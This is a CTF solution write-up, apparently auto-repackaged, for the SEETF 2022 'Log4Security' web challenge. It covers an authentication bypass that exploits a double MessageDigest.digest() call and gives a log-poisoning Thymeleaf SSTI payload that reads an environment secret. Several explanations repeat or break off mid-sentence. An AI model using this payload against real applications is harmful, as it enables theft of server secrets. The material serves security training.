# Log4Security - Solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9CA45E956A9696E2`
> Repository: Social-Engineering-Experts/SEETF-2022-Public
> Original path: web/log4security/solve/solve.md
> Source: https://github.com/Social-Engineering-Experts/SEETF-2022-Public/blob/68714374f3d316a6cb89357e8149f85a89c2c78c/web/log4security/solve/solve.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** SEETF 2022 Public
**Difficulty:** 

## Description

In /api/preferences, the request body is deserialized into a UserPreferences object. We can see that the name, location, and logging attributes are modified. The following request will enable logging for our user.

## Concept

In /api/preferences, the request body is deserialized into a UserPreferences object. We can see that the name, location, and logging attributes are modified. The following request will enable logging for our user.

## Objective

Reproduce the documented solution for Log4Security - Solution and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Step 1 - Enable Logging Through API
- Step 1 - Enable Logging Through API (command 2)
- Step 1 - Enable Logging Through API (command 3)
- Step 2 - Authentication

## Tools

strings

## Phases

### analysis: Step 1 - Enable Logging Through API

In /api/preferences, the request body is deserialized into a UserPreferences object. We can see that the name, location, and logging attributes are modified. The following request will enable logging for our user.

```java
@PostMapping("/api/preferences")
@ResponseBody
public String preferences(@RequestBody UserPreferences preferences) {
    try {
        userPreferences.setName(preferences.getName());
        userPreferences.setLocation(preferences.getLocation());
        userPreferences.setLogging(preferences.getLogging());
        return "OK";
    } catch (Exception e) {
        return "ERROR";
    }
}
```

### analysis: Step 1 - Enable Logging Through API (command 2)

In /api/preferences, the request body is deserialized into a UserPreferences object. We can see that the name, location, and logging attributes are modified. The following request will enable logging for our user.

```java
@Component
@Scope(value = "session", proxyMode = ScopedProxyMode.TARGET_CLASS)
public class UserPreferences {
    private String name = "User";
    private String location = "World";
    private Boolean logging = false;
    private Logger logger = null;
    private final String uuid = UUID.randomUUID().toString();

    ...

    public void setLogging(Boolean logging) {
        this.logging = logging;
        if (this.logging == true) {
            this.resetLogger();
        }
        else {
            this.logger = null;
        }
    }
}
```

### analysis: Step 1 - Enable Logging Through API (command 3)

In /api/preferences, the request body is deserialized into a UserPreferences object. We can see that the name, location, and logging attributes are modified. The following request will enable logging for our user.

Documented artifact:
POST /api/preferences HTTP/1.1

...

{
    "name":"User",
    "location":"World",
    "logging":true
}

### analysis: Step 2 - Authentication

In order to view our account logs, we need to supply a token. This must then match the SHA1 hash of the SUPER_SECRET environment variable. But notice that the above logic is a bit strange. If logging is enabled, then digestStorage.digest() is called twice. From the documentation, we can clearly see that: Therefore, the second time that digest() is called, it is calculating the SHA1 of an empty string. This hash allows us to authenticate successfully and view our logs.

```java
@PostMapping("/logs")
public String logs(@RequestParam("token") String token, Model model) {

    MessageDigest digestStorage;
    try {
        digestStorage = MessageDigest.getInstance("SHA-1");
        digestStorage.update(System.getenv("SUPER_SECRET").getBytes("ascii"));
    }
    catch (Exception e) {
        model.addAttribute("logs", "Error getting secret token, please contact CTF admins.");
        return "logs";
    }

    if (userPreferences.getLogging()) {
        userPreferences.getLogger().info("Logging in with token " + token);

        // Log login attempt
        String correctToken = new String(Hex.encodeHex(digestStorage.digest()));
        userPreferences.getLogger().info("Login attempt with token " + token + "=" + correctToken);
    }

    // Invalid token
    if (!token.equals(new String(Hex.encodeHex(digestStorage.digest())))) {
        model.addAttribute("logs", "Invalid token");
        return "logs";
    }
```

**Expected:** The digest method can be called once for a given number of updates. After digest has been called, the MessageDigest object is reset to its initialized state.

### analysis: Step 2 - Authentication (command 2)

In order to view our account logs, we need to supply a token. This must then match the SHA1 hash of the SUPER_SECRET environment variable. But notice that the above logic is a bit strange. If logging is enabled, then digestStorage.digest() is called twice. From the documentation, we can clearly see that: Therefore, the second time that digest() is called, it is calculating the SHA1 of an empty string. This hash allows us to authenticate successfully and view our logs.

```bash
echo -n "" | sha1
da39a3ee5e6b4b0d3255bfef95601890afd80709
```

**Expected:** The digest method can be called once for a given number of updates. After digest has been called, the MessageDigest object is reset to its initialized state.

### analysis: Step 3 - Log Poisoning and SSTI

First of all, notice that the User-Agent request header is logged for every request to /home. Next, notice that the Thymeleaf template uses expression preprocessing - i.e. the logs variable is expanded and included as part of the outer expression. Therefore, poisoning our logs with ' + @environment.getProperty('FLAG') + ' would yield: By poisoning the logs using the following, We would see this in /logs.

```java
@GetMapping("/home")
public String home(@RequestHeader("User-Agent") String userAgent, Model model) {
    if (userPreferences.getLogging()) {
        userPreferences.getLogger().info("Visited by " + userAgent);
    }
    model.addAttribute("name", userPreferences.getName());
    model.addAttribute("location", userPreferences.getLocation());
    return "home";
}
```

### analysis: Step 3 - Log Poisoning and SSTI (command 2)

First of all, notice that the User-Agent request header is logged for every request to /home. Next, notice that the Thymeleaf template uses expression preprocessing - i.e. the logs variable is expanded and included as part of the outer expression. Therefore, poisoning our logs with ' + @environment.getProperty('FLAG') + ' would yield: By poisoning the logs using the following, We would see this in /logs.

Documented artifact:
Account Logs
Back to home.

### analysis: Step 3 - Log Poisoning and SSTI (command 3)

First of all, notice that the User-Agent request header is logged for every request to /home. Next, notice that the Thymeleaf template uses expression preprocessing - i.e. the logs variable is expanded and included as part of the outer expression. Therefore, poisoning our logs with ' + @environment.getProperty('FLAG') + ' would yield: By poisoning the logs using the following, We would see this in /logs.

```java
${#strings.arraySplit('...' + @environment.getProperty('FLAG') + '...', T(org.apache.commons.lang3.StringUtils).LF)}
```

## Source

- Repository: `Social-Engineering-Experts/SEETF-2022-Public`
- Path: `web/log4security/solve/solve.md`
- Commit: `68714374f3d316a6cb89357e8149f85a89c2c78c`
- URL: https://github.com/Social-Engineering-Experts/SEETF-2022-Public/blob/68714374f3d316a6cb89357e8149f85a89c2c78c/web/log4security/solve/solve.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
